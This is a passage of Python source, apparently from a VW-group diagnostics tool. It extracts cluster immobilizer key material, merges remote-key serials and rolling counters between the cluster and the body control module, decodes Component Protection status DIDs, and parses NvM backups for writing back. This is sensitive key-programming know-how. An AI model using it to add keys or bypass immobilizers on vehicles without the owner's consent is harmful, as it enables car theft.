        recommended_entries = usable_raw_6a if raw_6a_matches_freq else reencrypted_6a_entries
    else:
        keys_source = "none"
        valid_ffb_keys = []
        recommended_entries = []

    return {
        "part_number": (info.get("metadata") or {}).get("part_number", ""),
        "vin": (info.get("metadata") or {}).get("vin", ""),
        "immo_mode": (info.get("metadata") or {}).get("immo_mode"),
        "kc_hex": kc_bytes.hex(),
        "gfa_hex": gfa_bytes.hex(),
        "ika_fpke_hex": ika_fpke_hex if ika_fpke_hex != "ff" * 16 else "",
        "k_ffb_hex": k_ffb_bytes.hex(),
        "learned_keys": learned_keys,
        "allowed_keys": allowed_keys,
        "queue_count": queue_count,
        "all_transponder_ids": all_transponder_ids,
        "active_transponders": active_transponders,
        "valid_ffb_keys": valid_ffb_keys,
        "keys_source": keys_source,
        "decoded_eel_6a": decoded_6a,
        "raw_6a_matches_freq": raw_6a_matches_freq,
        "recommended_entries": [(s, c.hex()) for s, c in recommended_entries],
    }


def bcm_merge_cluster_and_bcm_ffb_keys(
    cluster_mat: dict[str, Any],
    bcm_ffb_slots: list[dict[str, Any]] | None = None,
    *,
    freq_code: int | None = None,
) -> tuple[list[dict[str, Any]], str]:
    """Select FFB remote key records when adapting/syncing `09 BCM` with a `17` cluster.

    Priority:
      1. If `EEL 0x6A` contains a partial Additive Mode 5 queue (`len(valid_6a) < learned_keys` or
         `orig_key_number > len(valid_6a)`) AND `09 BCM` already stores distinct UHF remotes (excluding
         any bogus `EEL 0x67` LF transponder UIDs), merge existing `09 BCM` UHF remotes + newly queued
         `EEL 0x6A` UHF remotes (`source = "cluster_6a_plus_bcm"`).
      2. Otherwise, if `EEL 0x6A` has CRC-valid UHF FFB remote records, return them (`source = "cluster_6a"`),
         advancing rolling counters from `09 BCM` when the same remote Serial ID has a higher counter in BCM.
      3. When `EEL 0x6A` has NO valid UHF remote records and `09 BCM` already stores valid UHF remotes
         (not `EEL 0x67` LF transponder UIDs), preserve `09 BCM`'s existing UHF Serial IDs + rolling counters
         (`source = "bcm_preserved"`).
      4. Otherwise return `([], "none")` — NEVER fall back to `EEL 0x67` LF immobilizer transponder UIDs!
    """
    populated_bcm = sorted(
        [
            s
            for s in (bcm_ffb_slots or [])
            if s.get("populated")
            and str(s.get("display_id") or "").upper() not in ("", "—", "-", "00000000", "FFFFFFFF")
        ],
        key=lambda s: int(s.get("slot", 0)),
    )
    eff_freq = int(freq_code if freq_code is not None else 0x03) & 0xFF

    active_tp = list(cluster_mat.get("active_transponders") or [])
    tp_serials = {
        str(t.get("display_id") or "").upper()
        for t in active_tp
        if str(t.get("display_id") or "").upper() not in ("", "—", "-")
    } | {
        str(d).upper()
        for d in (cluster_mat.get("all_transponder_ids") or [])
        if str(d).upper() not in ("", "—", "-")
    }
    valid_6a = (
        list(cluster_mat.get("valid_ffb_keys") or [])
        if cluster_mat.get("keys_source") == "eel_0x6a"
        else []
    )
    valid_6a_serials = {
        str(k.get("display_id") or k.get("serial_id") or "").upper()
        for k in valid_6a
        if str(k.get("display_id") or k.get("serial_id") or "").upper()
    }
    bogus_lf_serials = tp_serials - valid_6a_serials

    valid_bcm: list[dict[str, Any]] = []
    seen_bcm_serials: set[str] = set()
    for sl in populated_bcm:
        disp = str(sl["display_id"]).upper()
        if disp in bogus_lf_serials or disp in seen_bcm_serials:
            continue
        seen_bcm_serials.add(disp)
        valid_bcm.append(sl)
    bcm_by_serial = {str(s["display_id"]).upper(): s for s in valid_bcm}

    if valid_6a:
        learned_keys = int(cluster_mat.get("learned_keys") or 0)
        is_partial_6a = (learned_keys > len(valid_6a)) or (
            learned_keys == 0 and any(int(k.get("orig_key_number") or 0) > len(valid_6a) for k in valid_6a)
        )
        distinct_bcm = [s for s in valid_bcm if str(s["display_id"]).upper() not in valid_6a_serials]
        if is_partial_6a and distinct_bcm:
            budget = max(0, 7 - len(valid_6a))
            if learned_keys > len(valid_6a):
                budget = min(budget, learned_keys - len(valid_6a))
            occupied_6a_slots = {
                int(k.get("orig_key_number") or k.get("slot_number") or 0)
                for k in valid_6a
                if 1 <= int(k.get("orig_key_number") or k.get("slot_number") or 0) <= 7
            }
            ordered_distinct_bcm = sorted(
                distinct_bcm,
                key=lambda s: (int(s.get("slot", 0)) in occupied_6a_slots, int(s.get("slot", 0))),
            )
            kept_bcm = ordered_distinct_bcm[:budget]
            if kept_bcm:
                merged_out: list[dict[str, Any]] = []
                seen_merged: set[str] = set()
                used_merged_slots: set[int] = set()
                staged_6a: list[dict[str, Any]] = []
                for k in valid_6a:
                    if len(staged_6a) >= 7:
                        break
                    disp = str(k.get("display_id") or k.get("serial_id") or "").upper()
                    if not disp or disp in seen_merged:
                        continue
                    pref_slot = int(k.get("orig_key_number") or k.get("slot_number") or 0)
                    hw_slot = _claim_ffb_hw_slot(pref_slot, used_merged_slots)
                    if hw_slot is None:
                        break
                    seen_merged.add(disp)
                    cnt = int(k.get("rolling_counter", 0))
                    b_match = bcm_by_serial.get(disp)
                    in_bcm = b_match is not None
                    if b_match is not None and int(b_match.get("rolling_counter", 0)) > cnt:
                        cnt = int(b_match["rolling_counter"])
                    item = dict(k)
                    item.update(
                        {
                            "slot_number": hw_slot,
                            "serial_id": disp,
                            "display_id": disp,
                            "rolling_counter": cnt,
                            "freq_code": int(k.get("freq_code", eff_freq)) if freq_code is None else eff_freq,
                            "source_kind": "cluster_6a",
                            "in_bcm": in_bcm,
                        }
                    )
                    staged_6a.append(item)
                for sl in kept_bcm:
                    if len(merged_out) + len(staged_6a) >= 7:
                        break
                    disp = str(sl["display_id"]).upper()
                    if disp in seen_merged:
                        continue
                    orig_bcm_slot = int(sl.get("slot", 0))
                    hw_slot = _claim_ffb_hw_slot(orig_bcm_slot, used_merged_slots)
                    if hw_slot is None:
                        break
                    seen_merged.add(disp)
                    ser_u32 = int(disp, 16)
                    merged_out.append(
                        {
                            "slot_number": hw_slot,
                            "orig_bcm_slot": orig_bcm_slot or hw_slot,
                            "serial_id": disp,
                            "serial_le_hex": ser_u32.to_bytes(4, "little").hex(),
                            "display_id": disp,
                            "rolling_counter": int(sl.get("rolling_counter", 0)),
                            "freq_code": eff_freq,
                            "flags_hex": "000000",
                            "source_kind": "bcm",
                            "in_bcm": True,
                            "bcm_synced": bool(sl.get("mask_synced")),
                            "desynced": bool(sl.get("desynced")),
                        }
                    )
                merged_out.extend(staged_6a)
                merged_out.sort(key=lambda item: int(item["slot_number"]))
                return merged_out, "cluster_6a_plus_bcm"

        out_6a: list[dict[str, Any]] = []
        seen_6a: set[str] = set()
        used_6a_slots: set[int] = set()
        for k in valid_6a:
            if len(out_6a) >= 7:
                break
            disp = str(k.get("display_id") or k.get("serial_id") or "").upper()
            if not disp or disp in seen_6a:
                continue
            pref_slot = int(k.get("orig_key_number") or k.get("slot_number") or 0)
            hw_slot = _claim_ffb_hw_slot(pref_slot, used_6a_slots)
            if hw_slot is None:
                break
            seen_6a.add(disp)
            cnt = int(k.get("rolling_counter", 0))
            b_match = bcm_by_serial.get(disp)
            in_bcm = b_match is not None
            if b_match is not None and int(b_match.get("rolling_counter", 0)) > cnt:
                cnt = int(b_match["rolling_counter"])
            item = dict(k)
            item.update(
                {
                    "slot_number": hw_slot,
                    "serial_id": disp,
                    "display_id": disp,
                    "rolling_counter": cnt,
                    "freq_code": int(k.get("freq_code", eff_freq)) if freq_code is None else eff_freq,
                    "source_kind": "cluster_6a",
                    "in_bcm": in_bcm,
                }
            )
            out_6a.append(item)
        out_6a.sort(key=lambda item: int(item["slot_number"]))
        return out_6a, "cluster_6a"

    if valid_bcm:
        out_bcm: list[dict[str, Any]] = []
        used_bcm_slots: set[int] = set()
        for idx, sl in enumerate(valid_bcm[:7], start=1):
            orig_bcm_slot = int(sl.get("slot", idx))
            hw_slot = _claim_ffb_hw_slot(orig_bcm_slot, used_bcm_slots)
            if hw_slot is None:
                break
            disp = str(sl["display_id"]).upper()
            ser_u32 = int(disp, 16)
            out_bcm.append(
                {
                    "slot_number": hw_slot,
                    "orig_bcm_slot": orig_bcm_slot,
                    "serial_id": disp,
                    "serial_le_hex": ser_u32.to_bytes(4, "little").hex(),
                    "display_id": disp,
                    "rolling_counter": int(sl.get("rolling_counter", 0)),
                    "freq_code": eff_freq,
                    "flags_hex": "000000",
                    "source_kind": "bcm",
                    "in_bcm": True,
                    "bcm_synced": bool(sl.get("mask_synced")),
                    "desynced": bool(sl.get("desynced")),
                }
            )
        out_bcm.sort(key=lambda item: int(item["slot_number"]))
        return out_bcm, "bcm_preserved"

    return [], "none"


# ────────────────────────────── BCM UDS & NvM Status Decoder ──────────────────────────────


def bcm_decode_status_dids(
    raw_dids: dict[int, bytes],
    nvm_slots: dict[int, tuple[bytes, ...]] | None = None,
    nvm_meta: dict[str, bytes] | None = None,
) -> dict[str, Any]:
    """Decode BCM Component Protection (`KS`) and FFB remote key status DIDs + optional NvM key slot reads."""
    cp_mismatch: int | None = None
    if 0x03DE in raw_dids and len(raw_dids[0x03DE]) >= 2:
        cp_mismatch = int.from_bytes(raw_dids[0x03DE][:2], "big")

    ika_virgin: bool | None = None
    if 0x0440 in raw_dids and len(raw_dids[0x0440]) >= 1:
        r0440 = raw_dids[0x0440]
        ika_virgin = bool((r0440[6] if len(r0440) >= 7 else r0440[0]) & 0x01)

    ks_subfunc_flags: int | None = None
    if 0x043F in raw_dids and len(raw_dids[0x043F]) >= 1:
        ks_subfunc_flags = raw_dids[0x043F][0]

    challenge_02e0 = raw_dids.get(0x02E0, b"").hex().upper()
    challenge_02f9_raw = raw_dids.get(0x02F9, b"")
    challenge_02f9_status = challenge_02f9_raw[0] if len(challenge_02f9_raw) >= 1 else None
    challenge_02f9 = challenge_02f9_raw[1:5].hex().upper() if len(challenge_02f9_raw) >= 5 else challenge_02f9_raw.hex().upper()

    # DID 0x0A65 (NvM 0x1C, 7 B): bits 1..2 of byte 0 encode ODIS DOP_TEXTTABLERadioFrequ2bit (0..3)
    rf_raw = raw_dids.get(0x0A65, b"")
    freq_code = ((rf_raw[0] >> 1) & 0x03) if len(rf_raw) >= 1 else 0x03
    freq_label = BCM_FREQUENCIES.get(freq_code, f"0x{freq_code:02X}")

    # DID 0x1983 (ODIS STRUC_STRUCRemotContrKey, 4 B):
    #   byte 0: key_number (0..15, 0xFF = not available / no recent press)
    #   byte 1 lo nibble: remote_control_button (0=lock, 1=unlock, 2=trunk, 3=not_actuated, 7=panic)
    #   byte 1 hi nibble: programmed_keys (0..7 = Anzahl angelernter Funkschlüssel)
    #   byte 2 hi nibble: code_in_capture_range (0=not_ok, 1=ok, 15=not_available)
    #   byte 3 lo nibble: battery_state_of_charge (0=not_ok, 1=ok, 15=not_available)
    #   byte 3 hi nibble: state_of_immobilizer (0=not_ok, 1=ok, 13=not_available)
    ffb_1983 = raw_dids.get(0x1983, b"")
    ffb_active_slot = ffb_1983[0] if len(ffb_1983) >= 1 else None
    ffb_buttons = (ffb_1983[1] & 0x0F) if len(ffb_1983) >= 2 else None
    ffb_learned_count = ((ffb_1983[1] >> 4) & 0x0F) if len(ffb_1983) >= 2 else None
    ffb_capture_range = ((ffb_1983[2] >> 4) & 0x0F) if len(ffb_1983) >= 3 else None
    ffb_battery_state = (ffb_1983[3] & 0x0F) if len(ffb_1983) >= 4 else None
    ffb_sync_state = ((ffb_1983[3] >> 4) & 0x0F) if len(ffb_1983) >= 4 else None

    ffb_24a6 = raw_dids.get(0x24A6, b"").hex().upper()

    slot_mask_learned = 0
    slot_mask_synced = 0
    if nvm_meta and "nvm_03" in nvm_meta and len(nvm_meta["nvm_03"]) >= 1:
        m03 = nvm_meta["nvm_03"]
        slot_mask_learned = m03[0]
        if len(m03) >= 4:
            slot_mask_synced = m03[3]

    slots: list[dict[str, Any]] = []
    if nvm_slots:
        for slot_idx in range(1, 8):
            entry = nvm_slots.get(slot_idx)
            if not entry:
                continue
            ser_be = entry[0]
            cnt_be = entry[1] if len(entry) >= 2 else b""
            sync_raw = entry[2] if len(entry) >= 3 else b""
            ser_u32 = int.from_bytes(ser_be[:4], "big") if len(ser_be) >= 4 else 0
            cnt_u32 = int.from_bytes(cnt_be[:4], "big") if len(cnt_be) >= 4 else 0
            sync_code = sync_raw[0] if len(sync_raw) >= 1 else None
            populated = len(ser_be) >= 4 and ser_be[:4] not in (b"\x00" * 4, b"\xff" * 4)
            bit = 1 << slot_idx
            slots.append(
                {
                    "slot": slot_idx,
                    "populated": populated,
                    "serial_be_hex": ser_be[:4].hex().upper(),
                    "display_id": f"{ser_u32:08X}" if populated else "—",
                    "rolling_counter": cnt_u32 if populated else 0,
                    "counter_hex": cnt_be[:4].hex().upper(),
                    "sync_code": sync_code,
                    "desynced": bool(populated and sync_code == 2),
                    "mask_learned": bool(slot_mask_learned & bit),
                    "mask_synced": bool(slot_mask_synced & bit) or bool(populated and sync_code == 0),
                }
            )

    cp_active_flag = bool(cp_mismatch is not None and cp_mismatch >= 0x1F)
    return {
        "cp_mismatch_counter": cp_mismatch,
        "cp_active_fault": cp_active_flag,
        "cp_active": cp_active_flag,
        "cp_0440_hex": raw_dids.get(0x0440, b"").hex().upper(),
        "ika_virgin": ika_virgin,
        "ks_subfunc_flags": ks_subfunc_flags,
        "challenge_02e0": challenge_02e0,
        "challenge_02f9": challenge_02f9,
        "challenge_02f9_status": challenge_02f9_status,
        "freq_code": freq_code,
        "freq_label": freq_label,
        "rf_0a65_hex": rf_raw.hex().upper(),
        "ffb_1983_hex": ffb_1983.hex().upper(),
        "ffb_learned_count": ffb_learned_count,
        "ffb_active_slot": ffb_active_slot,
        "ffb_buttons": ffb_buttons,
        "ffb_capture_range": ffb_capture_range,
        "ffb_battery_state": ffb_battery_state,
        "ffb_sync_state": ffb_sync_state,
        "ffb_24a6_hex": ffb_24a6,
        "slot_mask_learned": slot_mask_learned,
        "slot_mask_synced": slot_mask_synced,
        "ffb_slots": slots,
    }


def bcm_is_b2000_or_checksum_dtc(dtc_entry_or_code: dict[str, Any] | int | str) -> bool:
    """Return True if a BCM DTC entry or 24-bit UDS code is a `B2000xx` internal / NvM checksum fault."""
    if isinstance(dtc_entry_or_code, dict):
        disp = str(dtc_entry_or_code.get("display") or "").strip().upper()
        if disp.startswith("B2000"):
            return True
        code_int = dtc_entry_or_code.get("code_int")
        if isinstance(code_int, int):
            return code_int in BCM_B2000_UDS_DTC_CODES
        raw_code = str(dtc_entry_or_code.get("code") or "").strip()
        if raw_code:
            return bcm_is_b2000_or_checksum_dtc(raw_code)
        return False
    if isinstance(dtc_entry_or_code, int):
        return dtc_entry_or_code in BCM_B2000_UDS_DTC_CODES
    txt = str(dtc_entry_or_code or "").strip().upper()
    if txt.startswith("B2000"):
        return True
    cleaned = txt.replace("0X", "")
    if len(cleaned) == 6 and all(c in "0123456789ABCDEF" for c in cleaned):
        return int(cleaned, 16) in BCM_B2000_UDS_DTC_CODES
    return False


def bcm_parse_nvm_backup_payload(data: bytes | bytearray | memoryview | str | dict[str, Any]) -> dict[int, bytes]:
    """Parse a `bcm_nvm_backup.json` mapping or `bcm_nvm_logical.bin` TLV stream (`[id:1B][len_be:2B][payload]`)."""
    import json

    if isinstance(data, (bytes, bytearray, memoryview)):
        raw = bytes(data)
        trimmed = raw.lstrip(b"\xef\xbb\xbf \t\r\n")
        if trimmed.startswith(b"{"):
            try:
                return bcm_parse_nvm_backup_payload(raw.decode("utf-8-sig"))
            except (UnicodeDecodeError, json.JSONDecodeError, ValueError):
                if raw.startswith(b"\xef\xbb\xbf") or trimmed.startswith((b'{"', b"{\n", b"{\r", b"{ ")):
                    raise
        out_bin: dict[int, bytes] = {}
        off = 0
        while off < len(raw):
            if off + 3 > len(raw):
                raise ValueError(f"Truncated BCM NvM TLV header at byte offset {off}")
            nvm_id = raw[off]
            blk_len = int.from_bytes(raw[off + 1 : off + 3], "big")
            off += 3
            if off + blk_len > len(raw):
                raise ValueError(
                    f"Truncated BCM NvM block 0x{nvm_id:02X} at offset {off}: expected {blk_len} B, have {len(raw) - off} B"
                )
            if blk_len > 0x0FFA:
                raise ValueError(f"BCM NvM block 0x{nvm_id:02X} payload length {blk_len} B exceeds 4090 B UDS 0x3D limit")
            if 1 <= nvm_id <= 0xFF and nvm_id not in BCM_NVM_EXCLUDED_23_3D_IDS and blk_len > 0:
                out_bin[nvm_id] = raw[off : off + blk_len]
            off += blk_len
        if not out_bin:
            raise ValueError("BCM NvM TLV binary contains no writable NvM blocks")
        return out_bin

    raw_str = data.lstrip("\ufeff") if isinstance(data, str) else None
    obj: Any = json.loads(raw_str) if raw_str is not None else data
    if not isinstance(obj, dict):
        raise ValueError("BCM NvM JSON backup must be a JSON object")
    if "nvm_blocks" in obj:
        blocks_map = obj.get("nvm_blocks")
    elif any(k in obj for k in ("ecu_kind", "operation", "timestamp_utc")):
        raise ValueError("BCM NvM JSON backup does not contain an 'nvm_blocks' mapping")
    else:
        blocks_map = obj
    if not isinstance(blocks_map, dict):
        raise ValueError("BCM NvM JSON backup does not contain an 'nvm_blocks' mapping")
    out_json: dict[int, bytes] = {}
    for raw_k, raw_v in blocks_map.items():
        k_str = str(raw_k).strip()
        if k_str in ("passport", "profile_id", "nvm_block_count", "nvm_total_bytes", "xcp_sram_included", "xcp_sram_size", "xcp_sram_readable_bytes"):
            continue
        nvm_id = int(k_str, 16) if k_str.lower().startswith("0x") else int(k_str, 10)
        if not (1 <= nvm_id <= 0xFF) or nvm_id in BCM_NVM_EXCLUDED_23_3D_IDS:
            continue
        hex_str = "".join(str(raw_v).split()).replace("0x", "").replace("0X", "")
        pay_b = bytes.fromhex(hex_str)
        if len(pay_b) > 0x0FFA:
            raise ValueError(f"BCM NvM block 0x{nvm_id:02X} payload length {len(pay_b)} B exceeds 4090 B UDS 0x3D limit")
        if pay_b:
            out_json[nvm_id] = pay_b
    if not out_json:
        raise ValueError("BCM NvM JSON backup contains no writable NvM blocks")
    return out_json
